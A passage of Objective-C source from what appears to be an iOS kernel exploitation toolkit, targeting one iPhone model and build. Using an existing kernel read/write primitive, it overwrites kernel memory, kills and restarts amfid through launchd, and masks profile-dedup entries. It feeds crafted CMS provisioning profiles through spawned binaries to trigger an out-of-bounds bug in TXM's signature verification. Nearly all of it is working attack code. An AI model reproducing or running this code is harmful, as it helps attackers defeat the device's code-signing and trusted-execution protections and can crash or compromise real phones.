    memcpy(out->tail, tail, 32);
    return YES;
}

static void KPXTInitCandidatePages(uint64_t threadKobj, KPTXTStackWatch *w) {
    if (w->pagesInit) return;
    w->pagesInit = YES;
    if (!w->pages) return;
    [w->pages removeAllObjects];
    if (!KPIsKernelPtr39(threadKobj)) return;
    uint8_t buf[0x1000];
    memset(buf, 0, sizeof(buf));
    if (krw_kreadbuf(threadKobj, buf, sizeof(buf)) != KRWStatusOK) {
        if (krw_kreadbuf(threadKobj, buf, 0x800) != KRWStatusOK) return;
    }
    NSMutableSet<NSNumber *> *set = [NSMutableSet set];
    for (size_t i = 0; i + 8 <= sizeof(buf); i += 8) {
        uint64_t raw = 0;
        memcpy(&raw, buf + i, 8);
        uint64_t v = KPXTNormKPtr(raw);
        if (!KPIsKernelPtr39(v)) continue;
        uint64_t pg = v & ~UINT64_C(0x3fff);
        uint64_t cand[3] = { pg, pg + 0x4000ULL, pg - 0x4000ULL };
        for (int k = 0; k < 3; k++) {
            uint64_t p = cand[k];
            if (KPIsKernelPtr39(p)) [set addObject:@(p)];
        }
    }
    for (NSNumber *n in set) {
        [w->pages addObject:n];
        if (w->pages.count >= 900) break;
    }
}

static BOOL KPXTWriteSmallSync(NSString *path, NSData *data) {
    int fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd < 0) return NO;
    size_t left = data.length;
    const uint8_t *p = (const uint8_t *)data.bytes;
    while (left > 0) {
        ssize_t w = write(fd, p, left);
        if (w <= 0) { close(fd); return NO; }
        p += w;
        left -= (size_t)w;
    }
    fsync(fd);
    close(fd);
    return YES;
}

@interface KPTXTAttemptObs : NSObject
@property (nonatomic, assign) BOOL fileSetupOK;
@property (nonatomic, assign) BOOL innerSeen;
@property (nonatomic, assign) BOOL outerSeen;
@property (nonatomic, assign) BOOL amfidSeen;
@property (nonatomic, assign) BOOL tailMatchPayload;
@property (nonatomic, assign) BOOL tailMatchOrig;
@property (nonatomic, assign) BOOL prefixMatchPayload;
@property (nonatomic, assign) BOOL prefixMatchOrig;
@property (nonatomic, assign) BOOL spawnCalled;
@property (nonatomic, assign) BOOL workerFinished;
@property (nonatomic, assign) BOOL sessionUsable;
@property (nonatomic, assign) uint64_t obsCtxSize;
@property (nonatomic, assign) int32_t spawnRet;
@property (nonatomic, assign) pid_t childPid;
@property (nonatomic, assign) int32_t waitStatus;
@property (nonatomic, assign) BOOL haveWait;
@property (nonatomic, assign) BOOL stillRunning;
@property (nonatomic, assign) NSUInteger dedupBefore;
@property (nonatomic, assign) NSUInteger dedupAfter;
@property (nonatomic, assign) int maskedCount;
@property (nonatomic, assign) int restoredCount;
@property (nonatomic, assign) uint32_t amfidPidOld;
@property (nonatomic, assign) uint32_t amfidPidNew;
@property (nonatomic, assign) int32_t amfidKillRet;
@property (nonatomic, assign) BOOL bundleCopied;
@property (nonatomic, assign) double totalMs;
@property (nonatomic, copy) NSString *childOutShort;
@property (nonatomic, copy) NSString *note;
@end

@implementation KPTXTAttemptObs
@end

static NSDictionary *KPXTExecuteAttempt(KPXTLd *lctx, uint64_t slide, size_t commOff,
                                        KPTXTStackWatch *watch, dispatch_queue_t spawnQueue,
                                        NSString *label, int pairIdx, NSString *kindStr,
                                        BOOL isTrigger, NSData *profileData,
                                        NSData *origCMS, NSUInteger origProfileLen,
                                        NSString *rootDir, NSString *execName,
                                        NSString *srcExecPath, NSUInteger srcExecSize,
                                        NSData *infoPlistData, NSString *uuidStr,
                                        NSMutableString *report) {
    KPTXTAttemptObs *o = [[KPTXTAttemptObs alloc] init];
    o.sessionUsable = YES;
    o.amfidKillRet = -999;
    o.spawnRet = -999;
    double tStart = KPXTMonoSec();
    NSMutableString *ioReport = [NSMutableString string];
    NSString *docsDir = KPXTDocumentsDir();

    NSString *suffix = [NSString stringWithFormat:@"%d%@", pairIdx, isTrigger ? @"t" : @"s"];
    NSString *bundleDir = [rootDir stringByAppendingPathComponent:[NSString stringWithFormat:@"P%@.app", suffix]];
    NSString *execPath = [bundleDir stringByAppendingPathComponent:execName];
    NSString *provPath = [bundleDir stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSString *plistPath = [bundleDir stringByAppendingPathComponent:@"Info.plist"];
    NSString *tag = [NSString stringWithFormat:@"tx%@%@", isTrigger ? @"t" : @"s", suffix];

    uint64_t maskAddrs[256];
    uint64_t maskOrigs[256];
    int nMask = 0;
    NSMutableString *stageStr = [NSMutableString stringWithFormat:
        @"txm-bug pair=%d kind=%@ layoutGroupLabel=%@ len=%lu root=%@",
        pairIdx, kindStr, label, (unsigned long)profileData.length, rootDir.lastPathComponent];

    @try {
        BOOL dirOK = KPXT_LdMkdirChmod(lctx, bundleDir, 0755, ioReport);
        BOOL binOK = NO;
        BOOL plistOK = NO;
        BOOL provOK = NO;
        if (dirOK) {
            binOK = KPXT_LdCopyDataFile(lctx, srcExecPath, execPath, srcExecSize, ioReport);
            plistOK = KPXT_LdWriteData(lctx, plistPath, infoPlistData, 0644, ioReport);
            provOK = KPXT_LdWriteData(lctx, provPath, profileData, 0644, ioReport);
        }
        o.bundleCopied = binOK;
        o.fileSetupOK = dirOK && binOK && plistOK && provOK;
        KPXTOut(report, @"[%@] file setup: dir=%d bin=%d plist=%d prov=%d (provLen=%lu execLen=%lu)",
                label, dirOK, binOK, plistOK, provOK, (unsigned long)profileData.length, (unsigned long)srcExecSize);
        if (!o.fileSetupOK) {
            KPXTOut(report, @"[%@] ioReport tail:\n%@", label, ioReport);
            o.note = @"SETUP_FAIL";
            o.workerFinished = YES;
            o.sessionUsable = lctx->s->havePending;
            return @{ @"obs": o, @"usable": @(o.sessionUsable) };
        }

        // Restart amfid via launchd SIGKILL to drop in-memory profile caches.
        uint32_t oldAmfid = commOff ? KPXTFindPidByComm(slide, commOff, "amfid") : 0;
        o.amfidPidOld = oldAmfid;
        if (oldAmfid > 1 && lctx->killFn) {
            uint64_t ka[2] = { (uint64_t)oldAmfid, 9 };
            uint64_t kr = 0;
            if (KPRSessionCall(lctx->s, lctx->killFn, ka, 2, NULL, 0, 5000, &kr, ioReport, "txm.kill_amfid")) {
                o.amfidKillRet = KPRRetInt32(kr);
            }
            uint32_t newAmfid = 0;
            for (int i = 0; i < 60; i++) {
                usleep(50000);
                newAmfid = KPXTFindPidByComm(slide, commOff, "amfid");
                if (newAmfid > 1 && newAmfid != oldAmfid) break;
            }
            o.amfidPidNew = newAmfid;
            usleep(300000);
            KPXTOut(report, @"[%@] amfid restart: old=%u killRet=%d new=%u", label, oldAmfid, o.amfidKillRet, newAmfid);
        } else {
            KPXTOut(report, @"[%@] amfid pid not found via allproc (commOff=%zu old=%u) — continuing without restart",
                    label, commOff, oldAmfid);
        }

        // Snapshot & mask dedup nodes matching this profile UUID so XNU does not skip TXM call 17.
        NSMutableArray<NSNumber *> *tmpNodes = [NSMutableArray array];
        o.dedupBefore = KPTXDedupListNodes(slide, tmpNodes);
        nMask = KPXTMaskMatchingDedupNodes(slide, uuidStr, maskAddrs, maskOrigs, 256);
        o.maskedCount = nMask;

        // Pre-zero previously learned stack slots so stale values from older attempts cannot false-positive.
        BOOL pzInner = NO, pzOuter = NO, pzAmfid = NO;
        if (watch->innerSlot && KPIsKernelPtr39(watch->innerSlot)) {
            if (krw_kwrite64_exact(watch->innerSlot, 0) == KRWStatusOK) {
                uint64_t v = 1;
                krw_kreadbuf(watch->innerSlot, &v, 8);
                pzInner = (v == 0);
            }
        }
        if (watch->outerSlot && KPIsKernelPtr39(watch->outerSlot)) {
            if (krw_kwrite64_exact(watch->outerSlot, 0) == KRWStatusOK) {
                uint64_t v = 1;
                krw_kreadbuf(watch->outerSlot, &v, 8);
                pzOuter = (v == 0);
            }
        }
        if (watch->amfidSlot && KPIsKernelPtr39(watch->amfidSlot)) {
            if (krw_kwrite64_exact(watch->amfidSlot, 0) == KRWStatusOK) {
                uint64_t v = 1;
                krw_kreadbuf(watch->amfidSlot, &v, 8);
                pzAmfid = (v == 0);
            }
        }
        KPXTOut(report, @"[%@] pre-trigger: dedupBefore=%lu masked=%d prezero(inner=%d outer=%d amfid=%d) knownSlots(inner=0x%llx outer=0x%llx)",
                label, (unsigned long)o.dedupBefore, nMask, pzInner, pzOuter, pzAmfid,
                (unsigned long long)watch->innerSlot, (unsigned long long)watch->outerSlot);

        // Plant executable path at pathAddr (outside workBase 0..0x800 window used by spawn helper).
        uint64_t pathAddr = lctx->bufBase + 0x10000;
        BOOL pathPlanted = KPRPlantString(lctx->s, lctx->setjmpFn, pathAddr, execPath.UTF8String, ioReport, "txm.exec_p");

        stageStr = [NSMutableString stringWithFormat:
            @"TXM_RISK_%@ pair=%d kind=%@ profLen=%lu label=%@ (panic in TXM EL2 0x170494ec expected on hit)",
            kindStr, pairIdx, isTrigger ? @"TRIGGER r=s=e (u1=u2=1, L=1)" : @"SAFE r=s=1 (L~256)",
            (unsigned long)profileData.length, label];
        KPXTSetDurableStage(stageStr);
        KPXTWriteTraceSync([NSString stringWithFormat:@"BREADCRUMB_WRITTEN %@ pathPlanted=%d", stageStr, pathPlanted]);

        if (!pathPlanted) {
            KPXTOut(report, @"[%@] failed to plant execPath for spawn; skipping spawn", label);
            o.note = @"PATH_PLANT_FAIL";
            o.workerFinished = YES;
        } else {
            __block KPRSpawnResult sr;
            sr = (KPRSpawnResult){0};
            sr.spawnRet = -999;
            NSMutableString *workerRep = [[NSMutableString alloc] init];
            dispatch_group_t spawnGroup = dispatch_group_create();
            KPRSession *sPtr = lctx->s;
            int64_t fnAdj = lctx->fnAdjust;
            uint64_t workBase = lctx->bufBase;
            NSString *scratchDir = docsDir;
            NSString *tagCopy = tag;

            dispatch_group_async(spawnGroup, spawnQueue, ^{
                @try {
                    KPRLaunchdSpawnAndCapture(sPtr, fnAdj, workBase, pathAddr, NULL, 0,
                                              scratchDir, tagCopy, 800, YES, &sr, workerRep);
                } @catch (NSException *ex) {
                    sr.spawnRet = -998;
                    sr.called = NO;
                    (void)ex;
                }
            });

            double pStart = KPXTMonoSec();
            double pollDeadline = pStart + 8.0;
            BOOL innerCaptured = NO;
            const uint64_t expInner = watch->innerExp;
            const uint64_t expOuter1 = KPStripKernelPtr39(kXTUnslidMACVNodeOuterRA1 + slide);
            const uint64_t expOuter2 = KPStripKernelPtr39(kXTUnslidMACVNodeOuterRA2 + slide);
            const uint64_t expAmfid = watch->amfidExp;

            while (dispatch_group_wait(spawnGroup, DISPATCH_TIME_NOW) != 0) {
                double now = KPXTMonoSec();
                if (now > pollDeadline) break;

                if (watch->innerSlot && !innerCaptured) {
                    uint64_t v = 0;
                    if (krw_kreadbuf(watch->innerSlot, &v, 8) == KRWStatusOK && v != 0 &&
                        KPStripKernelPtr39(v) == expInner) {
                        KPTXTFrameObs fo;
                        if (KPXTReadFrameObs(watch->innerSlot, &fo) && fo.valid) {
                            innerCaptured = YES;
                            o.innerSeen = YES;
                            o.obsCtxSize = fo.ctxSize;
                            o.prefixMatchPayload = (fo.ctxSize == profileData.length &&
                                                    memcmp(fo.head, profileData.bytes, 32) == 0);
                            o.prefixMatchOrig = (fo.ctxSize == origProfileLen &&
                                                 memcmp(fo.head, origCMS.bytes, 32) == 0);
                            if (fo.ctxSize >= 32 && fo.ctxSize <= profileData.length) {
                                o.tailMatchPayload = (memcmp(fo.tail, profileData.bytes + profileData.length - 32, 32) == 0);
                            }
                            if (fo.ctxSize >= 32 && fo.ctxSize <= origCMS.length) {
                                o.tailMatchOrig = (memcmp(fo.tail, origCMS.bytes + origCMS.length - 32, 32) == 0);
                            }
                        }
                    }
                }

                if (watch->outerSlot && !o.outerSeen) {
                    uint64_t v = 0;
                    if (krw_kreadbuf(watch->outerSlot, &v, 8) == KRWStatusOK && v != 0 &&
                        KPStripKernelPtr39(v) == watch->outerExp) {
                        o.outerSeen = YES;
                    }
                }
                if (watch->amfidSlot && !o.amfidSeen) {
                    uint64_t v = 0;
                    if (krw_kreadbuf(watch->amfidSlot, &v, 8) == KRWStatusOK && v != 0 &&
                        KPStripKernelPtr39(v) == watch->amfidExp) {
                        o.amfidSeen = YES;
                    }
                }

                BOOL needDiscovery = (watch->innerSlot == 0 || watch->outerSlot == 0 || watch->amfidSlot == 0);
                if (needDiscovery) {
                    if (!watch->pagesInit) {
                        KPXTInitCandidatePages(sPtr->thread, watch);
                    }
                    NSUInteger nPages = watch->pages.count;
                    if (nPages > 0) {
                        NSUInteger toScan = MIN((NSUInteger)8, nPages);
                        for (NSUInteger k = 0; k < toScan; k++) {
                            NSUInteger idx = (watch->scanCursor + k) % nPages;
                            uint64_t pg = [watch->pages[idx] unsignedLongLongValue];
                            if (!KPIsKernelPtr39(pg)) continue;
                            uint64_t pageBuf[512];
                            if (krw_kreadbuf(pg, pageBuf, sizeof(pageBuf)) != KRWStatusOK) continue;
                            for (int q = 0; q < 512; q++) {
                                uint64_t val = pageBuf[q];
                                if (!val) continue;
                                uint64_t sv = KPStripKernelPtr39(val);
                                uint64_t addr = pg + (uint64_t)q * 8ULL;
                                if (sv == expOuter1 || sv == expOuter2) {
                                    o.outerSeen = YES;
                                    if (!watch->outerSlot) {
                                        watch->outerSlot = addr;
                                        watch->outerExp = sv;
                                    }
                                } else if (sv == expAmfid) {
                                    o.amfidSeen = YES;
                                    if (!watch->amfidSlot) {
                                        watch->amfidSlot = addr;
                                        watch->amfidExp = expAmfid;
                                    }
                                } else if (sv == expInner) {
                                    if (!watch->innerSlot && !innerCaptured) {
                                        KPTXTFrameObs fo;
                                        if (KPXTReadFrameObs(addr, &fo) && fo.valid) {
                                            watch->innerSlot = addr;
                                            innerCaptured = YES;
                                            o.innerSeen = YES;
                                            o.obsCtxSize = fo.ctxSize;
                                            o.prefixMatchPayload = (fo.ctxSize == profileData.length &&
                                                                    memcmp(fo.head, profileData.bytes, 32) == 0);
                                            o.prefixMatchOrig = (fo.ctxSize == origProfileLen &&
                                                                 memcmp(fo.head, origCMS.bytes, 32) == 0);
                                            if (fo.ctxSize <= profileData.length) {
                                                o.tailMatchPayload = (memcmp(fo.tail, profileData.bytes + profileData.length - 32, 32) == 0);
                                            }
                                            if (fo.ctxSize <= origCMS.length) {
                                                o.tailMatchOrig = (memcmp(fo.tail, origCMS.bytes + origCMS.length - 32, 32) == 0);
                                            }
                                        }
                                    } else if (watch->innerSlot) {
                                        o.innerSeen = YES;
                                    }
                                }
                            }
                            if (watch->innerSlot && watch->outerSlot && watch->amfidSlot) break;
                        }
                        watch->scanCursor = (watch->scanCursor + toScan) % nPages;
                    }
                }
                usleep(800);
            }

            if (dispatch_group_wait(spawnGroup, DISPATCH_TIME_NOW) != 0) {
                KPXTWriteTraceSync([NSString stringWithFormat:@"POLL_WINDOW_ENDED_BEFORE_WORKER label=%@ (waiting bounded worker join...)", label]);
                long wres = dispatch_group_wait(spawnGroup, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(45.0 * NSEC_PER_SEC)));
                if (wres != 0) {
                    // KPRSessionCall calls carry finite timeouts; keep waiting without returning so stack session never dangles.
                    KPXTWriteTraceSync([NSString stringWithFormat:@"WORKER_JOIN_EXTENDED_WAIT label=%@", label]);
                    while (dispatch_group_wait(spawnGroup, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC))) != 0) {
                    }
                }
                o.workerFinished = YES;
            } else {
                o.workerFinished = YES;
            }

            if (o.workerFinished) {
                o.spawnCalled = sr.called;
                o.spawnRet = sr.spawnRet;
                o.childPid = sr.childPid;
                o.haveWait = sr.haveWait;
                o.waitStatus = sr.waitStatus;
                o.stillRunning = sr.stillRunning;
                if (sr.childOutput.length) {
                    NSString *s = sr.childOutput;
                    if (s.length > 200) s = [s substringToIndex:200];
                    o.childOutShort = s;
                }
                // Append worker session diagnostics to durable trace only on anomalies.
                BOOL anomaly = (sr.spawnRet != 0) || (sr.called == NO);
                if (anomaly) {
                    KPXTWriteTraceSync([NSString stringWithFormat:@"workerRep for %@:\n%@", label, workerRep]);
                }
            }
        }

        KPXTSetDurableStage([NSString stringWithFormat:@"attempt_returned label=%@ (still %s)", label,
                             isTrigger ? "TRIGGER" : "SAFE"]);
    } @finally {
        // Restore masked dedup keys always (if phone has not panicked).
        int restored = 0;
        for (int i = 0; i < nMask; i++) {
            if (krw_kwrite64_exact(maskAddrs[i], maskOrigs[i]) == KRWStatusOK) {
                uint64_t rb = 0;
                krw_kreadbuf(maskAddrs[i], &rb, 8);
                if (rb == maskOrigs[i]) restored++;
            }
        }
        o.restoredCount = restored;
        NSMutableArray<NSNumber *> *afterNodes = [NSMutableArray array];
        o.dedupAfter = KPTXDedupListNodes(slide, afterNodes);
        o.totalMs = (KPXTMonoSec() - tStart) * 1000.0;
    }

    KPXTOut(report,
            @"[%@] RESULT inner=%d outer=%d amfid=%d obsCtxSize=%llu (payloadLen=%lu origLen=%lu) prePay=%d preOrig=%d tailPay=%d tailOrig=%d | dedup %lu->%lu masked=%d restored=%d | spawn called=%d ret=%d pid=%d wait=%d st=0x%x running=%d | amfid %u->%u killRet=%d | done=%d usable=%d ms=%.0f",
            label, o.innerSeen, o.outerSeen, o.amfidSeen,
            (unsigned long long)o.obsCtxSize, (unsigned long)profileData.length, (unsigned long)origProfileLen,
            o.prefixMatchPayload, o.prefixMatchOrig, o.tailMatchPayload, o.tailMatchOrig,
            (unsigned long)o.dedupBefore, (unsigned long)o.dedupAfter, o.maskedCount, o.restoredCount,
            o.spawnCalled, o.spawnRet, (int)o.childPid, o.haveWait, (unsigned int)o.waitStatus, o.stillRunning,
            o.amfidPidOld, o.amfidPidNew, o.amfidKillRet,
            o.workerFinished, o.sessionUsable, o.totalMs);
    if (o.childOutShort.length) {
        KPXTOut(report, @"[%@] childOut: %@", label, o.childOutShort);
    }

    return @{ @"obs": o, @"usable": @(o.sessionUsable) };
}

@interface KPTXMWindowBugModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end

@implementation KPTXMWindowBugModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"root.txm.window_l4_oob";
        _title = @"TXM Bit-Reader L<4 Bug Check";
        _subtitle = @"24A446 TXM ECDSA window init OOB (r=s=e -> u1=u2=1, L=1) via TXM call 17 profile path. May panic/reboot!";
        _icon = @"exclamationmark.shield.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run (reboot-risk manual probe)";
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString stringWithString:@"=== KexProofV6 · TXM Bit-Reader L<4 Bug Check ===\n"];
    self.lastRunPassed = NO;
    self.statusSummary = @"Running";

    NSString *docsDir = KPXTDocumentsDir();
    NSString *stagePath = [docsDir stringByAppendingPathComponent:@"txm_bug_stage.txt"];
    NSString *tracePath = KPXTTraceFilePath();
    NSString *bootPath = [docsDir stringByAppendingPathComponent:@"txm_boottime.bin"];

    struct timeval btNow = {0};
    size_t btLen = sizeof(btNow);
    sysctlbyname("kern.boottime", &btNow, &btLen, NULL, 0);

    NSData *prevStage = [NSData dataWithContentsOfFile:stagePath];
    NSString *prevStageStr = prevStage ? ([[NSString alloc] initWithData:prevStage encoding:NSUTF8StringEncoding] ?: @"") : @"";
    NSData *prevBtData = [NSData dataWithContentsOfFile:bootPath];
    BOOL bootChanged = NO;
    if (prevBtData.length == sizeof(struct timeval)) {
        struct timeval prevBt = {0};
        memcpy(&prevBt, prevBtData.bytes, sizeof(prevBt));
        bootChanged = (prevBt.tv_sec != btNow.tv_sec) || (prevBt.tv_usec != btNow.tv_usec);
        [report appendFormat:@"Boottime check: prev=%lld.%06d now=%lld.%06d changed=%d\n",
         (long long)prevBt.tv_sec, (int)prevBt.tv_usec, (long long)btNow.tv_sec, (int)btNow.tv_usec, bootChanged];
    } else {
        [report appendFormat:@"Boottime check: no previous boottime stored (first run of this build).\n"];
    }
    NSData *btStore = [NSData dataWithBytes:&btNow length:sizeof(btNow)];
    KPXTWriteSmallSync(bootPath, btStore);
    KPXTFsyncDir(docsDir);

    if (prevStageStr.length) {
        [report appendFormat:@"Previous stage file:\n%@\n", prevStageStr];
    }
    NSString *prevTrace = [NSString stringWithContentsOfFile:tracePath encoding:NSUTF8StringEncoding error:nil];
    if (prevTrace.length) {
        NSArray<NSString *> *lines = [prevTrace componentsSeparatedByString:@"\n"];
        NSUInteger start = lines.count > 40 ? lines.count - 40 : 0;
        NSMutableArray<NSString *> *tail = [NSMutableArray array];
        for (NSUInteger i = start; i < lines.count; i++) {
            if (lines[i].length) [tail addObject:lines[i]];
        }
        [report appendFormat:@"=== PREVIOUS RUN TRACE TAIL (last %lu non-empty lines) ===\n%@\n",
         (unsigned long)tail.count, [tail componentsJoinedByString:@"\n"]];
        NSString *prevSave = [docsDir stringByAppendingPathComponent:@"txm_bug_trace_prev.log"];
        [[NSFileManager defaultManager] removeItemAtPath:prevSave error:nil];
        [[NSFileManager defaultManager] moveItemAtPath:tracePath toPath:prevSave error:nil];
    }
    KPXTFsyncDir(docsDir);

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    KPXTOut(report, @"Device: %@ / %@ | pid=%d uid=%d euid=%d bootChanged=%d",
            machine, build, getpid(), getuid(), geteuid(), bootChanged);

    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        self.statusSummary = @"Target mismatch (need iPhone16,1 24A446)";
        KPXTOut(report, @"VERDICT: TARGET_MISMATCH");
        return report;
    }
    if (!krw_is_ready()) {
        self.statusSummary = @"KRW not ready — tap KRW (Terminus) first";
        KPXTOut(report, @"BLOCKED: KRW not initialized. Tap 'KRW (Terminus)' first, then run this module.");
        KPXTOut(report, @"VERDICT: KRW_NOT_READY");
        return report;
    }

    NSString *bundlePath = NSBundle.mainBundle.bundlePath;
    NSString *provPath = [bundlePath stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *origCMS = [NSData dataWithContentsOfFile:provPath];
    if (!origCMS.length) {
        NSString *alt = [NSBundle.mainBundle pathForResource:@"embedded" ofType:@"mobileprovision"];
        if (alt) origCMS = [NSData dataWithContentsOfFile:alt];
    }
    if (!origCMS.length) {
        self.statusSummary = @"embedded.mobileprovision unreadable";
        KPXTOut(report, @"BLOCKED: cannot read own embedded.mobileprovision.");
        KPXTOut(report, @"VERDICT: PROFILE_READ_FAIL");
        return report;
    }
    NSMutableArray<NSData *> *genuineCerts = nil;
    NSString *uuidStr = nil;
    NSData *eContent = nil;
    BOOL parsedCMS = KPXTExtractGenuineCertsAndUUID(origCMS, &genuineCerts, &uuidStr, &eContent);
    KPXTOut(report, @"Orig profile: len=%lu parsedCMS=%d genuineCerts=%lu uuid=%@ eContentLen=%lu",
            (unsigned long)origCMS.length, parsedCMS, (unsigned long)genuineCerts.count,
            uuidStr ?: @"(nil)", (unsigned long)eContent.length);
    if (!parsedCMS || genuineCerts.count == 0) {
        self.statusSummary = @"CMS cert parse failed";
        KPXTOut(report, @"VERDICT: CMS_PARSE_FAIL");
        return report;
    }

    NSString *srcExecPath = NSBundle.mainBundle.executablePath;
    NSString *srcInfoPath = [bundlePath stringByAppendingPathComponent:@"Info.plist"];
    NSData *infoData = [NSData dataWithContentsOfFile:srcInfoPath];
    NSDictionary *execAttr = [[NSFileManager defaultManager] attributesOfItemAtPath:srcExecPath error:nil];
    NSUInteger srcExecSize = [execAttr[NSFileSize] unsignedLongValue];
    NSString *execName = srcExecPath.lastPathComponent;
    KPXTOut(report, @"Bundle files: exec=%@ size=%lu infoPlistLen=%lu execName=%@",
            srcExecPath, (unsigned long)srcExecSize, (unsigned long)infoData.length, execName);
    if (!srcExecPath.length || srcExecSize < 0x10000 || !infoData.length || !execName.length) {
        self.statusSummary = @"Bundle source files invalid";
        KPXTOut(report, @"VERDICT: BUNDLE_SRC_INVALID");
        return report;
    }

    NSData *cC0 = KPXTBlob(kXT_CERT_C0, sizeof(kXT_CERT_C0));
    NSData *cMTrig = KPXTBlob(kXT_CERT_M_TRIG, sizeof(kXT_CERT_M_TRIG));
    NSData *cMSafe = KPXTBlob(kXT_CERT_M_SAFE, sizeof(kXT_CERT_M_SAFE));
    NSData *cI = KPXTBlob(kXT_CERT_I, sizeof(kXT_CERT_I));
    NSData *cSTrig = KPXTBlob(kXT_CERT_S_TRIG, sizeof(kXT_CERT_S_TRIG));
    NSData *cSSafe = KPXTBlob(kXT_CERT_S_SAFE, sizeof(kXT_CERT_S_SAFE));

    struct { int group; BOOL prepend; int rootSel; } pairSpecs[6] = {
        { 0, NO, 0 },
        { 1, NO, 1 },
        { 2, NO, 0 },
        { 0, YES, 1 },
        { 1, YES, 0 },
        { 2, YES, 1 },
    };

    NSString *rootA = @"/var/tmp/kptxm";
    NSString *rootB = [docsDir stringByAppendingPathComponent:@"kptxm_root"];
    NSString *rootDirs[2] = { rootA, rootB };
    NSString *rootNames[2] = { @"var_tmp", @"docs_dir" };

    NSMutableArray<NSDictionary *> *runPlan = [NSMutableArray array];
    for (int p = 0; p < 6; p++) {
        int g = pairSpecs[p].group;
        BOOL prepend = pairSpecs[p].prepend;
        int rsel = pairSpecs[p].rootSel;
        for (int pass = 0; pass < 2; pass++) {
            BOOL isTrig = (pass == 1);
            NSMutableArray<NSData *> *ours = [NSMutableArray array];
            if (g == 0) {
                [ours addObject:isTrig ? cSTrig : cSSafe];
                [ours addObject:cSSafe];
            } else if (g == 1) {
                [ours addObject:isTrig ? cMTrig : cMSafe];
                [ours addObject:cI];
            } else {
                [ours addObject:cC0];
                [ours addObject:isTrig ? cMTrig : cMSafe];
                [ours addObject:cI];
            }
            NSMutableArray<NSData *> *full = [NSMutableArray array];
            if (prepend) {
                [full addObjectsFromArray:ours];
                [full addObjectsFromArray:genuineCerts];
            } else {
                [full addObjectsFromArray:genuineCerts];
                [full addObjectsFromArray:ours];
            }
            NSData *cms = KPXTBuildCMSWithCertList(origCMS, full);
            NSUInteger cnt = cms ? KPXTCountCertsInCMS(cms) : 0;
            NSUInteger wantCnt = genuineCerts.count + ours.count;
            NSString *label = [NSString stringWithFormat:@"p%d-%@-%@-%@", p, rootNames[rsel],
                               prepend ? @"pre" : @"app",
                               isTrig ? @"TRIG" : @"SAFE"];
            if (!cms || cnt != wantCnt) {
                KPXTOut(report, @"DER self-check FAILED for %@ (cmsLen=%lu certs=%lu want=%lu) — skipping",
                        label, (unsigned long)cms.length, (unsigned long)cnt, (unsigned long)wantCnt);
                continue;
            }
            [runPlan addObject:@{
                @"label": label,
                @"pair": @(p),
                @"kind": isTrig ? @"TRIG" : @"SAFE",
                @"trigger": @(isTrig),
                @"cms": cms,
                @"root": rootDirs[rsel],
                @"group": @(g),
                @"prepend": @(prepend),
            }];
        }
    }
    KPXTOut(report, @"Prepared %lu DER-verified CMS runs (safe r=s=1 L~256 before each trigger r=s=e u1=u2=1 L=1).",
            (unsigned long)runPlan.count);

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    KPXTOut(report, @"KRW ready: base=0x%llx slide=0x%llx caps=0x%llx",
            (unsigned long long)info.kernelBase, (unsigned long long)slide, (unsigned long long)info.capabilities);

    BOOL bulkActive = KPS3BeginBulkSession(report);
    KPXTOut(report, @"Bulk session active: %d", bulkActive);

    BOOL lsStarted = NO;
    KPRSession ls;
    memset(&ls, 0, sizeof(ls));
    uint64_t lbuf = 0;
    int64_t ldFnAdjust = 0;
    BOOL sessionUsable = YES;
    NSUInteger totalInnerSeen = 0, totalTrigTailMatch = 0, totalOuterSeen = 0, totalDedupDeltaPos = 0;
    NSUInteger triggerRunsDone = 0, triggerRunsReachingFrame = 0;
    NSString *finalVerdict = @"TXM_TRIGGER_TEST_COMPLETE_NO_REBOOT";
    NSString *summaryText = @"Done";

    @try {
        uint64_t roStart = 0, roEnd = 0;
        KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
        KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
        KPRSetROZoneBounds(roStart, roEnd);

        uint64_t selfProc = KPFindSelfProc24A446(slide, report);
        uint64_t selfTask = selfProc ? (selfProc + KP24A446ProcTaskOffset) : 0;
        uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
        uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
        uint64_t launchdProc = KPS3FindProcByPid24A446(1, slide, report);
        uint64_t launchdTask = launchdProc ? (launchdProc + KP24A446ProcTaskOffset) : 0;
        uint32_t lPid = 0;
        if (launchdProc) KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
        uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
        uint64_t lPrTask = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) : 0;
        KPXTOut(report, @"proc preflight: selfProc=0x%llx selfTask=0x%llx launchdProc=0x%llx launchdTask=0x%llx lPid=%u",
                (unsigned long long)selfProc, (unsigned long long)selfTask,
                (unsigned long long)launchdProc, (unsigned long long)launchdTask, lPid);
        if (!launchdProc || lPid != 1 || lPrTask != launchdTask || !selfTask || prTask != selfTask) {
            finalVerdict = @"PREFLIGHT_PROC_LAYOUT_FAIL";
            summaryText = @"Process/task preflight failed";
            self.statusSummary = summaryText;
            KPXTOut(report, @"VERDICT: %@", finalVerdict);
            return report;
        }

